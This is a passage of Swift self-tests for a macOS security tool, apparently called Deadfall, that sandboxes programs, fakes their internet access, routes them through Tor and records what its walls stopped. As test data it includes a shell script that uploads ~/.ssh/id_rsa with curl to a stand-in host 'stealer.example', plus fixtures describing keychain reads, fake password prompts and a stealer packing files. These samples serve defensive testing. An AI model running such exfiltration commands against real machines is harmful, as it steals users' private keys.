        if let (pid, home) = try? Cage.launch(script, internet: .cut) {
            var status: Int32 = 0
            waitpid(pid, &status, 0)
            let out = (try? String(contentsOf: home.appending(path: "result"), encoding: .utf8)) ?? ""
            check(out.contains("DONE") && !out.contains("LEAK") && !out.contains("KEYCHAIN") && out.contains("TRASH"),
                  "cage walls off the real home and keychain, serves trash, survives a hostile file name (got: \(out.split(separator: "\n")))")
            check(Cage.taken(home: home) == ["SSH key"], "cage sees which trash was taken (\(Cage.taken(home: home)))")
            try? FileManager.default.removeItem(at: home)
        } else { check(false, "cage launches") }
        try? FileManager.default.removeItem(at: secret)

        // The fake internet: a caged upload is seen in full and answered by "INetSim" (a second fake internet here),
        // HTTPS shows the site's name, and nothing gets around it.
        final class Heard<T>: @unchecked Sendable {
            private let lock = NSLock(); private var items: [T] = []
            func add(_ r: T) { lock.withLock { items.append(r) } }
            var all: [T] { lock.withLock { items } }
        }
        let cageHeard = Heard<FakeInternet.Request>(), inetsimHeard = Heard<FakeInternet.Request>()
        if let inetsim = FakeInternet.start(onRequest: { inetsimHeard.add($0) }),
           let fake = FakeInternet.start(inetsim: "127.0.0.1:\(inetsim.port)", onRequest: { cageHeard.add($0) }) {
            let net = dir.appending(path: "net.sh")
            try? """
            R="$HOME/net"
            /usr/bin/curl -s -m 5 -F "f=@$HOME/.ssh/id_rsa" http://stealer.example/upload > "$R.post"
            /usr/bin/curl -s -m 5 https://stealer.example/key >/dev/null 2>&1
            /usr/bin/curl -s -m 3 --noproxy '*' http://1.1.1.1/ >/dev/null 2>&1 && echo DIRECT >> "$R"
            echo DONE >> "$R"
            """.write(to: net, atomically: true, encoding: .utf8)
            if let (pid, home) = try? Cage.launch(net, internet: .fake, proxy: fake.port) {
                waitpid(pid, nil, 0)
                let out = (try? String(contentsOf: home.appending(path: "net"), encoding: .utf8)) ?? ""
                let answer = (try? String(contentsOf: home.appending(path: "net.post"), encoding: .utf8)) ?? ""
                let got = cageHeard.all, upload = got.first { $0.method == "POST" }
                let trash = (try? Data(contentsOf: home.appending(path: ".ssh/id_rsa"))) ?? Data("-".utf8)
                check(out.contains("DONE") && !out.contains("DIRECT"), "fake internet: a caged app can't go around it (\(out))")
                check(upload?.url == "http://stealer.example/upload" && upload?.sent.range(of: trash) != nil && upload?.answeredBy == "INetSim",
                      "fake internet: sees the upload in full and hands it to INetSim (\(got.map { "\($0.method) \($0.url) \($0.sent.count) \($0.answeredBy)" }))")
                check(inetsimHeard.all.first?.url == "http://stealer.example/upload" && inetsimHeard.all.first?.sent == upload?.sent,
                      "fake internet: INetSim gets the same request")
                check(answer.contains("fake internet"), "fake internet: the app gets INetSim's answer")
                check(got.contains { $0.method == "CONNECT" && $0.host == "stealer.example" }, "fake internet: secure requests show the site's name")
                try? FileManager.default.removeItem(at: home)
            } else { check(false, "cage launches with the fake internet") }
            fake.stop(); inetsim.stop()
        } else { check(false, "fake internet starts") }
        check(FakeInternet.endpoint("10.0.0.5:8080") != nil && FakeInternet.endpoint("inetsim") == nil, "INetSim addresses are host:port")
        check(FakeInternet.parse(Data("CONNECT a.example:443 HTTP/1.1\r\n\r\nHELLO".utf8))?.rest == Data("HELLO".utf8), "bytes sent before a tunnel opens are kept")

        // The walls: name lookups shut both ways whenever the internet is; other programs' sockets and signals, what it
        // writes running, and Deadfall's own log always; and every wall tagged so the log can say what it stopped.
        for mode in Cage.Internet.allCases {
            let p = Cage.profile(home: URL(fileURLWithPath: "/tmp/probe"), target: URL(fileURLWithPath: "/tmp/x"), internet: mode, proxy: 1234)
            let dns = !p.contains(#"(allow network-outbound (literal "/private/var/run/mDNSResponder"))"#) && p.contains(#"(global-name "com.apple.dnssd.service")"#)
                && p.contains(#"(global-name "com.apple.nsurlsessiond")"#)
            check(dns == (mode != .real) && p.contains(#"(subpath "/Library/Application Support/Deadfall")"#)
                  && p.contains("(deny network-outbound (remote unix-socket) ") && p.contains("(deny signal ") && p.contains("(allow signal (target same-sandbox))")
                  && p.contains(#"(deny process-exec (subpath "/tmp/probe") "#)
                  && p.split(separator: "\n").filter { $0.hasPrefix("(deny") }.allSatisfy { $0.hasSuffix(#"(with message "deadfall-probe"))"#) }
                  && p.contains(#"(allow network-outbound (remote ip "localhost:1234"))"#) == (mode == .fake || mode == .tor),
                  "the \(mode) cage's walls (\(p))")
        }
        if let (pid, home) = try? Cage.launch(URL(fileURLWithPath: "/usr/bin/curl"), arguments: ["-s", "-m", "5", "--noproxy", "*", "https://example.com"], internet: .cut) {
            var status: Int32 = 0
            waitpid(pid, &status, 0)
            check((status >> 8) & 0xFF == 6, "a caged app can't look up a web address itself (curl exit \((status >> 8) & 0xFF), 6 means it couldn't)")
            try? FileManager.default.removeItem(at: home)
        } else { check(false, "cage launches curl") }

        // Tor mode, offline: a stub SOCKS5 server stands in for Tor. It must get names, never addresses Deadfall looked up,
        // this cage's own password, and plain web requests in origin form. A refusal comes back as 502, and a tunnel carries bytes both ways.
        let stub = Heard<[UInt8]>(), torHeard = Heard<FakeInternet.Request>(), token = UUID().uuidString
        let stubParams = NWParameters.tcp
        stubParams.requiredInterfaceType = .loopback
        if let socks = try? NWListener(using: stubParams, on: .any) {
            socks.newConnectionHandler = { c in
                c.start(queue: .global())
                DispatchQueue.global().async {
                    func read(_ n: Int) -> [UInt8] {
                        var out: [UInt8] = []
                        let got = DispatchSemaphore(value: 0)
                        c.receive(minimumIncompleteLength: n, maximumLength: n) { d, _, _, _ in out = d.map { [UInt8]($0) } ?? []; got.signal() }
                        got.wait()
                        return out
                    }
                    func readUntil(_ end: String) -> [UInt8] {
                        var all: [UInt8] = []
                        while !String(decoding: all, as: UTF8.self).hasSuffix(end) { let b = read(1); if b.isEmpty { break }; all += b }
                        return all
                    }
                    let greeting = read(3)
                    c.send(content: Data([5, 2]), completion: .idempotent)
                    let auth = read(2), user = read(Int(auth.last ?? 0)), plen = read(1), pass = read(Int(plen.first ?? 0))
                    c.send(content: Data([1, 0]), completion: .idempotent)
                    let head = read(5), name = read(Int(head.last ?? 0)), port = read(2), host = String(decoding: name, as: UTF8.self)
                    [greeting, auth + user + plen + pass, head + name + port].forEach(stub.add)
                    c.send(content: Data([5, host == "fail.example" ? 4 : 0, 0, 1, 0, 0, 0, 0, 0, 0]), completion: .idempotent)
                    let answer: Data
                    switch host {
                    case "plain.example": stub.add(readUntil("\r\n\r\n")); answer = Data("HTTP/1.1 200 OK\r\nContent-Length: 5\r\n\r\nhello".utf8)
                    case "echo.example": answer = Data(readUntil("QUIT\r\n"))
                    default: return c.cancel()
                    }
                    c.send(content: answer, contentContext: .finalMessage, isComplete: true, completion: .contentProcessed { _ in c.cancel() })
                }
            }
            let up = DispatchSemaphore(value: 0)
            socks.stateUpdateHandler = { if case .ready = $0 { up.signal() } }
            socks.start(queue: .global())
            if up.wait(timeout: .now() + 3) == .success, let socksPort = socks.port?.rawValue,
               let tor = FakeInternet.start(tor: .init(port: socksPort, password: token), onRequest: { torHeard.add($0) }) {
                let script = dir.appending(path: "tor.sh")
                try? """
                R="$HOME/tor"
                /usr/bin/curl -s -m 10 http://plain.example:8080/hi > "$R.plain"
                /usr/bin/curl -s -m 10 -o /dev/null -w '%{http_connect}' https://fail.example/ > "$R.fail"
                /usr/bin/curl -s -m 10 -p dict://echo.example:2628/d:hello > "$R.echo"
                """.write(to: script, atomically: true, encoding: .utf8)
                if let (pid, home) = try? Cage.launch(script, internet: .tor, proxy: tor.port) {
                    waitpid(pid, nil, 0)
                    func out(_ name: String) -> String { (try? String(contentsOf: home.appending(path: "tor.\(name)"), encoding: .utf8)) ?? "" }
                    let seen = stub.all, sent = seen.map { String(decoding: $0, as: UTF8.self) }
                    check(out("plain") == "hello" && seen.contains([5, 1, 2])
                          && seen.contains([1, 8] + Array("deadfall".utf8) + [UInt8(token.utf8.count)] + Array(token.utf8))
                          && seen.contains([5, 1, 0, 3, 13] + Array("plain.example".utf8) + [0x1F, 0x90]),
                          "Tor mode: plain web goes out through SOCKS as a name, with this cage's password (got \(out("plain")), \(seen))")
                    check(sent.contains { $0.hasPrefix("GET /hi HTTP/1.1\r\n") && $0.contains("connection: close\r\n") && !$0.contains("proxy-") },
                          "Tor mode: the site gets the request in origin form, closed after one answer (\(sent.filter { $0.contains("HTTP") }))")
                    check(out("fail") == "502", "Tor mode: a site Tor can't reach is a 502 (got \(out("fail")))")
                    check(out("echo").contains("DEFINE ! hello") && out("echo").contains("QUIT"), "Tor mode: a tunnel carries bytes both ways (got \(out("echo")))")
                    check(torHeard.all.contains { $0.url == "http://plain.example:8080/hi" && $0.answeredBy == "Tor" }
                          && torHeard.all.contains { $0.method == "CONNECT" && $0.host == "fail.example" && $0.answeredBy == "Tor" },
                          "Tor mode: every request is listed (\(torHeard.all.map { "\($0.method) \($0.url) \($0.answeredBy)" }))")
                    try? FileManager.default.removeItem(at: home)
                } else { check(false, "cage launches in Tor mode") }
                tor.stop()
            } else { check(false, "stub Tor and the way out to it start") }
            socks.cancel()
        } else { check(false, "stub Tor listens") }
        // Encrypted DNS: a profile macOS takes, addresses you paste, and the settings read back as macOS keeps them
        let dnsProfile = EncryptedDNS.profile(name: "Quad9", url: "https://dns.quad9.net/dns-query", servers: ["9.9.9.9"])
            .flatMap { try? PropertyListSerialization.propertyList(from: $0, format: nil) as? [String: Any] }
        let dnsPayload = (dnsProfile?["PayloadContent"] as? [[String: Any]])?.first
        check(dnsProfile?["PayloadIdentifier"] as? String == EncryptedDNS.identifier && dnsProfile?["PayloadType"] as? String == "Configuration"
              && dnsPayload?["PayloadType"] as? String == "com.apple.dnsSettings.managed"
              && (dnsPayload?["DNSSettings"] as? [String: Any])?["ServerURL"] as? String == "https://dns.quad9.net/dns-query"
              && (dnsPayload?["DNSSettings"] as? [String: Any])?["ServerAddresses"] as? [String] == ["9.9.9.9"], "an encrypted DNS profile macOS can install")
        check(EncryptedDNS.address(" https://dns.nextdns.io/abc123 ")?.absoluteString == "https://dns.nextdns.io/abc123"
              && ["http://dns.example/q", "https://user:pw@dns.example/q", "https://dns example/q", "javascript:alert(1)", "https://localhost/q", ""]
                .allSatisfy { EncryptedDNS.address($0) == nil }, "only a plain https DNS address is taken")
        let neFile = FileManager.default.temporaryDirectory.appending(path: "deadfall-ne-\(UUID().uuidString).plist")
        let neWant = [EncryptedDNS.Setting(name: "NextDNS", app: "NextDNS", address: "https://dns.example/abc", on: false),
                      EncryptedDNS.Setting(name: "Encrypted DNS: Quad9", app: "", address: "https://dns.quad9.net/dns-query", on: true)]
        try? EncryptedDNS.fixture(neWant).write(to: neFile)
        let neGot = EncryptedDNS.now(neFile.path)
        check(neGot.count == 2 && neWant.allSatisfy(neGot.contains) && EncryptedDNS.provider(neGot.first(where: \.on)?.address ?? "")?.id == "quad9",
              "the encrypted DNS settings macOS has are read back (\(neGot))")
        check(EncryptedDNS.now(neFile.path + ".missing").isEmpty, "no network settings file, no DNS settings")
        let q9 = EncryptedDNS.Setting(name: "Encrypted DNS: Quad9", app: "", address: "https://dns.quad9.net/dns-query", on: true)
        let swapped = EncryptedDNS.Setting(name: "Encrypted DNS: Quad9", app: "", address: "https://dns.evil.example/q", on: true)
        check(!EncryptedDNS.mismatch(q9, ours: true, chosen: q9.address) && EncryptedDNS.mismatch(swapped, ours: true, chosen: q9.address)
              && !EncryptedDNS.mismatch(swapped, ours: false, chosen: q9.address),
              "a profile under Deadfall's name that sends lookups somewhere you didn't choose is pointed out")
        try? FileManager.default.removeItem(at: neFile)
        check(Tor.event("Dec 10 01:59:12.102 [notice] Opened Socks listener connection (ready) on 127.0.0.1:50481") == .port(50481)
              && Tor.event("Dec 10 01:59:19.000 [notice] Bootstrapped 95% (circuit_create): Establishing a Tor circuit") == .progress(95)
              && Tor.event("Dec 10 01:59:20.000 [notice] Bootstrapped 100% (done): Done") == .progress(100)
              && Tor.event("Dec 10 01:59:20.000 [err] Reading config failed--see warnings above.") == .error("Reading config failed--see warnings above.")
              && Tor.event("Dec 10 02:00:01.000 [warn] Problem bootstrapping. Stuck at 5% (conn): Connecting to a relay. (Network is unreachable; NOROUTE)") == .stuck
              && Tor.event("Dec 10 01:59:12.099 [notice] Tor 0.4.9.12 running on Darwin") == nil, "tor's log is read for its port, progress and errors")
        check(!FileManager.default.fileExists(atPath: Tor.bundle) || Tor.trusted(), "Tor Browser's tor passes the Tor Project signature check")
        // A program of yours listening where Tor would be isn't taken for Tor.
        let torSock = socket(AF_INET, SOCK_STREAM, 0)
        var addr = sockaddr_in(sin_len: UInt8(MemoryLayout<sockaddr_in>.size), sin_family: sa_family_t(AF_INET), sin_port: 0,
                               sin_addr: in_addr(s_addr: inet_addr("127.0.0.1")), sin_zero: (0, 0, 0, 0, 0, 0, 0, 0))
        var len = socklen_t(MemoryLayout<sockaddr_in>.size)
        let bound = withUnsafeMutablePointer(to: &addr) { a in
            a.withMemoryRebound(to: sockaddr.self, capacity: 1) { bind(torSock, $0, len) == 0 && listen(torSock, 1) == 0 && getsockname(torSock, $0, &len) == 0 }
        }
        let fakePort = UInt16(bigEndian: addr.sin_port)
        check(bound && Tor.listening(fakePort) && !Tor.vouched(fakePort) && !Tor.vouched(paths: []) && !Tor.vouched(paths: ["/bin/ls"]),
              "Tor mode won't use a listener that isn't the Tor Project's tor, or one it can't see, as another account's (port \(fakePort))")
        close(torSock)

        // What the walls stopped, in plain words, from the kernel's sandbox reports.
        func report(_ m: String) -> String { String(decoding: (try? JSONSerialization.data(withJSONObject: ["eventMessage": m + "\ndeadfall-x"])) ?? Data(), as: UTF8.self) }
        let h = Paths.home.path
        let reports = ["Sandbox: cat(1) deny(1) file-read-data \(h)/Library/Keychains/login.keychain-db",
                       "3 duplicate reports for Sandbox: zsh(2) deny(1) mach-lookup com.apple.SecurityServer",
                       "Sandbox: curl(3) deny(1) network-outbound /private/var/run/mDNSResponder",
                       "Sandbox: curl(3) deny(1) network-outbound remote:*:80",
                       "Sandbox: sh (x)(4) deny(1) process-exec* /usr/bin/osascript",
                       "Sandbox: ssh-add(5) deny(1) network-outbound /private/var/run/com.apple.launchd.AbC/Listeners",
                       "Sandbox: curl(3) deny(1) file-read-metadata \(h)",
                       "Sandbox: x(6) deny(1) file-write-create \(h)/Desktop/a b.txt",
                       "Sandbox: x(6) deny(1) iokit-open AppleKeyStore"].map { Cage.blocked(report($0)) }
        check(reports.map { $0?.what } == ["read ~/Library/Keychains/login.keychain-db", "open your keychain", "look up a web address",
                                           "connect to a server directly (port 80)", "run osascript", "use your SSH keys", nil,
                                           "change ~/Desktop/a b.txt", "iokit-open AppleKeyStore"]
              && reports.map { $0?.count } == [1, 3, 1, 1, 1, 1, nil, 1, 1] && reports.compactMap { $0 }.filter(\.serious).count == 3,
              "sandbox reports read as plain words (\(reports.map { "\($0?.what ?? "-") ×\($0?.count ?? 0)" }))")
        check(Cage.blocked(report("Sandbox: x(6) deny(1) mach-lookup com.apple.system.opendirectoryd.api")).map { $0.what == "check your password" && $0.serious } == true
              && Cage.blocked(report("Sandbox: x(6) deny(1) network-outbound /private/var/run/docker.sock"))?.what == "talk to /private/var/run/docker.sock"
              && Cage.blocked(report("Sandbox: x(6) deny(1) signal"))?.what == "stop or signal another program",
              "password checks, other programs' sockets and signals read as plain words")
        check(Cage.blocked(report("Sandbox: x(6) deny(1) lsopen"))?.what == "open another app or document"
              && Cage.blocked(report("Sandbox: x(6) deny(1) job-creation"))?.serious == true, "opening apps and starting jobs outside the cage read as plain words")
        if let home = try? Cage.makeHome() {
            // Never the real keychain: Deadfall's own tripwire guards it, and every self-test run would set off the alarm.
            let stopped = Heard<Cage.Blocked>(), keys = dir.appending(path: "keys.sh")
            let bait = Paths.home.appending(path: "Library/Caches/deadfall-selftest-\(UUID().uuidString)"), want = "read ~/Library/Caches/" + bait.lastPathComponent
            try? Data("x".utf8).write(to: bait)
            let watch = Cage.watch(home.lastPathComponent, { stopped.add($0) })
            try? "cat '\(bait.path)' > /dev/null 2>&1\n".write(to: keys, atomically: true, encoding: .utf8)
            if let (pid, _) = try? Cage.launch(keys, internet: .cut, home: home) { waitpid(pid, nil, 0) }
            // Its writes stay in its own home: nothing planted in /tmp for you to run later
            let planted = "/private/tmp/deadfall-selftest-\(UUID().uuidString)", plant = dir.appending(path: "plant.sh")
            try? "{ echo x > '\(planted)'; } 2>/dev/null; echo x > \"$HOME/kept\"; cp /bin/echo \"$HOME/e\"; \"$HOME/e\" x > \"$HOME/ran\" 2>/dev/null\n"
                .write(to: plant, atomically: true, encoding: .utf8)
            if let (pid, _) = try? Cage.launch(plant, internet: .cut, home: home) { waitpid(pid, nil, 0) }
            check(!FileManager.default.fileExists(atPath: planted) && FileManager.default.fileExists(atPath: home.appending(path: "kept").path),
                  "the cage keeps a program's writes inside its own home")
            check(FileManager.default.fileExists(atPath: home.appending(path: "e").path) && (try? Data(contentsOf: home.appending(path: "ran")))?.isEmpty != false,
                  "nothing a caged program writes can run, not even a copy of an Apple tool")
            try? FileManager.default.removeItem(atPath: planted)
            let end = Date().addingTimeInterval(15)        // the log can lag seconds behind under a busy build; done as soon as it arrives
            while Date() < end && !stopped.all.contains(where: { $0.what == want }) { usleep(100_000) }
            watch?.terminate()
            // GitHub's macOS runners don't pass the kernel's sandbox reports to the unified log, so there is nothing to hear there.
            check(ProcessInfo.processInfo.environment["GITHUB_ACTIONS"] == "true" || stopped.all.contains { $0.what == want && !$0.serious },
                  "the cage hears what its walls stopped (\(stopped.all.map(\.what)))")
            try? FileManager.default.removeItem(at: bait)
            try? FileManager.default.removeItem(at: home)
        } else { check(false, "cage home for the walls test") }

        // Network: live connections read from lsof, and the history counts a connection once per opening
        let conns = Audits.connections("""
        p720\ncMail\nf29\nPTCP\nn192.168.1.12:60496->17.156.200.43:993\nTST=ESTABLISHED\nTQR=0\nf30\nPTCP\nn192.168.1.12:60496->17.156.200.43:993\nTST=ESTABLISHED
        f31\nPTCP\nn192.168.1.12:60500->17.1.1.1:443\nTST=CLOSE_WAIT\nf32\nPTCP\n*:8080\nTST=LISTEN\np708\nccloudd\nf14\nPUDP\nn192.168.1.12:56249->17.248.207.66:443
        f15\nPUDP\nn*:5353\nf16\nPTCP\nn127.0.0.1:5000->127.0.0.1:6000\nTST=ESTABLISHED
        """)
        check(conns.map { "\($0.process) \($0.proto) \($0.remote)" } == ["cloudd UDP 17.248.207.66:443", "Mail TCP 17.156.200.43:993"],
              "live connections skip listeners, closing sockets, duplicates and this Mac (\(conns.map(\.remote)))")
        let key = "selftest|\(UUID().uuidString)", row = [Store.NetRow(key: key, process: "x", path: "/x", what: "1.2.3.4:443", listening: false)]
        Store.shared.recordNet(row, new: { _ in true }, at: Date())
        Store.shared.recordNet(row, new: { _ in false }, at: Date())          // still open at the next check
        Store.shared.recordNet(row, new: { _ in true }, at: Date())           // closed, then opened again
        check(Store.shared.netHistory(limit: 5000).first { $0.id == key }?.opened == 2, "the network history counts each opening once")
        Store.shared.exec("DELETE FROM net WHERE key LIKE 'selftest|%'")

        // The tripped wire lines baits up in the order they tripped, counting repeats
        let (dA, dB) = (Decoy.catalog[0], Decoy.catalog[1])
        func trip(_ id: String, _ time: String, _ target: String) -> Incident {
            Incident(id: id, time: time, severity: "critical", rule: "decoy", title: "T", detail: "", pid: 1, pgid: 1, scope: "",
                     exe: "/x", team: "", platform: false, target: target, action: "frozen")
        }
        let tr = TripwireView.trips([trip("2", "2026-01-01T00:00:05Z", dA.path), trip("1", "2026-01-01T00:00:01Z", dB.path),
                                     trip("3", "2026-01-01T00:00:09Z", dA.path), trip("4", "2026-01-01T00:00:12Z", "")], decoys: [dA, dB])
        check(tr.map(\.label) == [dB.label, dA.label, "x"] && tr.map(\.hits) == [1, 2, 1], "tripped baits line up in the order they tripped (\(tr.map(\.label)))")
        var child = trip("c", "", ""); child.chain = [ChainNode(pid: 4100, name: "drill", exe: "/d")]
        check(Drill.ours(trip("a", "", ""), group: 1, drill: "/d") && Drill.ours(child, group: 4100, drill: "/d")
              && !Drill.ours(trip("r", "", ""), group: 4100, drill: "/d"),
              "a fire drill settles only its own catches, never a real one by the same rule at the same moment")
        func read(_ n: Int, by app: String) -> Incident {
            Incident(id: "\(app)\(n)", time: "2026-01-01T00:01:\(String(format: "%02d", n % 60))Z", severity: "critical", rule: "guarded-file", title: "T",
                     detail: "", pid: 9, pgid: 9, scope: "", exe: "/Applications/\(app).app/Contents/MacOS/\(app)", team: "", platform: false,
                     target: "/Users/x/Library/Group Containers/notes/file\(n)", action: "frozen")
        }
        let flood = TripwireView.trips((0..<160).map { read($0, by: "Radix") } + (0..<8).map { read($0, by: "App\($0)") }, decoys: [dA, dB])
        let (shown, more) = TripwireView.split(flood)
        check(flood.first { $0.label == "Radix" }?.hits == 160 && flood.count == 9 && shown.count == TripwireView.cap && more.count == 3,
              "one app reading many guarded files is one bait, and the wire shows at most \(TripwireView.cap) before a +N chip (\(flood.count) baits)")

        // The catch storyline: old catches still load, new ones carry the chain the helper recorded, long chains fold
        let decoder = JSONDecoder()
        let oldLine = #"{"id":"a","time":"2026-01-01T00:00:00Z","severity":"critical","rule":"decoy","title":"T","detail":"D","pid":5,"pgid":5,"scope":"group","exe":"/tmp/x","team":"","platform":false,"target":"/t","action":"frozen"}"#
        let before = try? decoder.decode(Incident.self, from: Data(oldLine.utf8))
        check(before != nil && before?.chain == nil && before.map(Storyline.chain)?.map(\.name) == ["x"] && before.map(Storyline.text) == "",
              "a catch recorded before the storyline still loads, as the program caught on its own")
        let tricky = Protection.catches(in: Data((oldLine.dropLast() + #","chain":[{"pid":2,"name":"a\u202eb\nc","exe":"/tmp/a"},{"pid":3,"name":"d","exe":"/tmp/d"}]}"# + "\n").utf8)).found.first
        let bidiStory = tricky.map(Storyline.text) ?? ""
        check(!bidiStory.unicodeScalars.contains("\u{202E}") && bidiStory.split(separator: "\n").count == 2, "a program's name can't reverse text or add lines to the story (\(bidiStory))")
        func node(_ pid: Int, _ exe: String, _ args: String, _ signer: String, from: String? = nil) -> String {
            #"{"pid":\#(pid),"name":"\#((exe as NSString).lastPathComponent)","exe":"\#(exe)","args":[\#(args.split(separator: " ").map { "\"\($0)\"" }.joined(separator: ","))],"signer":"\#(signer)","started":"2026-12-10T18:00:00Z""#
                + (from.map { #","quarantine":"0083;675a1b2c;Safari;","from":"\#($0)""# } ?? "") + "}"
        }
        let nodes = [node(1, "/sbin/launchd", "/sbin/launchd", "apple"), node(532, "/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal", "Terminal", "apple"),
                     node(600, "/usr/bin/login", "login -pfl u /bin/zsh", "apple"), node(601, "/bin/zsh", "-zsh", "apple"), node(700, "/bin/bash", "bash install.sh", "apple"),
                     node(710, "/Users/u/Downloads/Setup.app/Contents/MacOS/Setup", "Setup", "adhoc", from: "https://evil.example/Setup.dmg"),
                     node(720, "/usr/bin/osascript", "osascript -e display•dialog", "apple")]
        let newLine = #"{"id":"b","time":"2026-12-10T18:01:00Z","severity":"critical","rule":"fake-password-prompt","title":"A script is asking for your password","detail":"D","pid":720,"pgid":700,"scope":"group","exe":"/usr/bin/osascript","team":"","platform":true,"target":"/usr/bin/osascript","action":"frozen","did":"showed a fake password prompt to capture your login password","chain":[\#(nodes.joined(separator: ","))],"responsible":\#(node(532, "/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal", "Terminal", "apple"))}"#
        let caught = try? decoder.decode(Incident.self, from: Data(newLine.utf8))
        let (head, hidden, tail) = Storyline.collapse(caught?.chain ?? [])
        check(caught?.chain?.count == 7 && caught?.responsible?.pid == 532 && head.map(\.name) == ["launchd", "Terminal"]
              && hidden.map(\.pid) == [600, 601, 700] && tail.map(\.name) == ["Setup", "osascript"] && Storyline.collapse([1, 2, 3, 4, 5]).hidden.isEmpty,
              "a long chain shows its start and the catch, the middle behind +N (\(head.map(\.name)) +\(hidden.count) \(tail.map(\.name)))")
        let story = caught.map(Storyline.text) ?? ""
        check(story.hasPrefix("1. launchd, process 1. Signed by Apple.") && story.contains("6. Setup, process 710. Ad-hoc signed")
              && story.contains("Downloaded from https://evil.example/Setup.dmg") && story.contains("7. osascript, process 720. Signed by Apple. (caught here)\n")
              && !story.contains("install.sh") && !story.contains("display")
              && story.hasSuffix("What it did: showed a fake password prompt to capture your login password."), "the storyline reads as plain text, without arguments (\(story))")
        // Only whole lines of the log are read, so a catch the helper is still writing waits for the next check
        let (found, used) = Protection.catches(in: Data((oldLine + "\n" + newLine + "\n" + #"{"id":"c","ti"#).utf8))
        check(found.map(\.id) == ["a", "b"] && used == oldLine.utf8.count + newLine.utf8.count + 2 && Protection.catches(in: Data("{".utf8)).used == 0,
              "new catches are read from where the last check stopped (\(found.map(\.id)), \(used) bytes)")
        // Deadfall's own alerts show no chain, and the preview alarm shows one
        let paused = Incident(id: "p", time: "", severity: "critical", rule: "tamper", title: "Something paused Deadfall's event stream", detail: "", pid: 0, pgid: 0,
                              scope: "process", exe: "/usr/bin/eslogger", team: "", platform: true, target: "/usr/bin/eslogger", action: "alert")
        let preview = MainActor.assumeIsolated { Storyline.chain(Alarm.sample).map(\.name) }      // --selftest runs on the main thread
        check(Storyline.chain(paused).isEmpty && preview == ["launchd", "Installer"], "Deadfall's own alerts don't mark a victim as caught")
        check(caught.map { Storyline.explanation($0, resolution: nil) } == "osascript showed a fake password prompt to capture your login password. Deadfall froze it on the spot, before it could go further. macOS counts it as started by Terminal.",
              "one plain sentence says what it did and what Deadfall did")
        // What it set loose and the files it was packing, as the helper records them, said plainly either way
        let looseLine = #"{"id":"f","time":"2026-12-10T18:02:00Z","severity":"critical","rule":"decoy","title":"T","detail":"D","pid":40,"pgid":40,"scope":"group","exe":"/tmp/stealer","team":"","platform":false,"target":"/t","action":"frozen","did":"opened a decoy","family":[{"pid":41,"group":44,"start":1765400000.5,"exe":"/usr/bin/curl"}],"held":[{"path":"/tmp/out/loot.zip","uid":501,"gid":0,"mode":420,"flags":0,"dev":16777232,"ino":99}]}"#
        let withLoose = try? decoder.decode(Incident.self, from: Data(looseLine.utf8))
        let frozenText = withLoose.map { Storyline.explanation($0, resolution: nil) } ?? "", goneText = withLoose.map { Storyline.explanation($0, resolution: "resumed") } ?? ""
        check(frozenText.hasSuffix("It had already set curl loose, frozen along with it. Deadfall locked a file it had just made and was about to send, so only an administrator can open it: /tmp/out/loot.zip.")
              && goneText.contains("curl loose, which continued with it. The file it was packing was given back") && caught.map { Storyline.loose($0, resolution: nil) } == "",
              "what it set loose and what was locked are said plainly (\(frozenText))")
        // The tamper check passes this very app against its own "release", catches a changed file, and still catches it once
        // whoever changed it signs it again; a published hash that isn't one vouches for nothing. Its code hash is the one
        // codesign prints, which is what the release workflow publishes.
        if Bundle.main.bundleURL.pathExtension == "app" {
            let fm = FileManager.default, tdir = fm.temporaryDirectory.appending(path: "deadfall-integrity-\(getpid())")
            try? fm.removeItem(at: tdir)
            defer { try? fm.removeItem(at: tdir) }
            let rel = tdir.appending(path: "v9.9.9"), copy = tdir.appending(path: "copy/Deadfall.app"), hash = rel.appending(path: "Deadfall-9.9.9.cdhash")
            for d in [rel, copy.deletingLastPathComponent()] { try? fm.createDirectory(at: d, withIntermediateDirectories: true) }
            sh("/usr/bin/ditto", [Bundle.main.bundlePath, copy.path])
            let printed = sh("/usr/bin/codesign", ["-dvvv", Bundle.main.bundlePath]).err.split(separator: "\n").first { $0.hasPrefix("CDHash=") }?.dropFirst(7)
            try? "\(printed ?? "")\n".write(to: hash, atomically: true, encoding: .utf8)
            func release(_ app: URL) -> Integrity.Result {
                let done = DispatchSemaphore(value: 0)
                var r = Integrity.Result(ok: false, what: "")
                Task.detached { r = await Integrity.release(version: "9.9.9", app: app, from: tdir); done.signal() }
                done.wait()
                return r
            }
            let untouched = release(copy)
            if let fh = try? FileHandle(forWritingTo: copy.appending(path: "Contents/Resources/Tripped.caf")) { fh.seekToEndOfFile(); fh.write(Data([0])); try? fh.close() }
            let broken = Integrity.signature(copy)
            sh("/usr/bin/codesign", ["-s", "-", "-f", copy.path])
            let resigned = Integrity.signature(copy), notRelease = release(copy)
            try? "not a hash\n".write(to: hash, atomically: true, encoding: .utf8)
            let garbage = release(URL(fileURLWithPath: Bundle.main.bundlePath))
            check(untouched.ok && Integrity.signature(URL(fileURLWithPath: Bundle.main.bundlePath)).ok && !broken.ok && resigned.ok && !notRelease.ok && !garbage.ok
                  && !Integrity.writable(copy).isEmpty && Integrity.writable(URL(fileURLWithPath: "/System/Applications/Calculator.app")).isEmpty,
                  "the tamper check passes the release and catches a changed file, signed again or not (\(untouched.what) | \(broken.what) | \(notRelease.what) | \(garbage.what))")
        }
        // The changelog as the app reads it: CHANGELOG.md, and a release's notes, in the shape changelog.mjs checks
        let changelogSample = "# Changelog\n\n<!--\n![Added](x) - ✚ not this\n-->\n\n## Unreleased\n\n![Fixed](u)\n\n- ✔ Soon.\n\n## 1.10.0 · 2026-12-12\n\n![Added](u)\n\n- ✚ **New** thing.\n\n![Security](u)\n\n- ⚑ Safer.\n\n## 1.9.0 · 2026-12-01\n\n![Removed](u)\n\n- ✖ Gone.\n"
        let parsed = Changelog.parse(changelogSample), released = parsed.filter { $0.version.first?.isNumber == true }
        check(parsed.map(\.version) == ["Unreleased", "1.10.0", "1.9.0"] && parsed[1].changes == [.init(kind: .added, text: "**New** thing."), .init(kind: .security, text: "Safer.")]
              && Changelog.parse("![Fixed](u)\n\n- ✔ A fix.\n").first == .init(version: "", changes: [.init(kind: .fixed, text: "A fix.")]),
              "the changelog and a release's notes read as versions of kinds and changes (\(parsed))")
        check(Updates.whatsNew(seen: "1.9.0", now: "1.10.0", in: released).map(\.version) == ["1.10.0"] && Updates.whatsNew(seen: nil, now: "1.9.0", in: released).map(\.version) == ["1.9.0"]
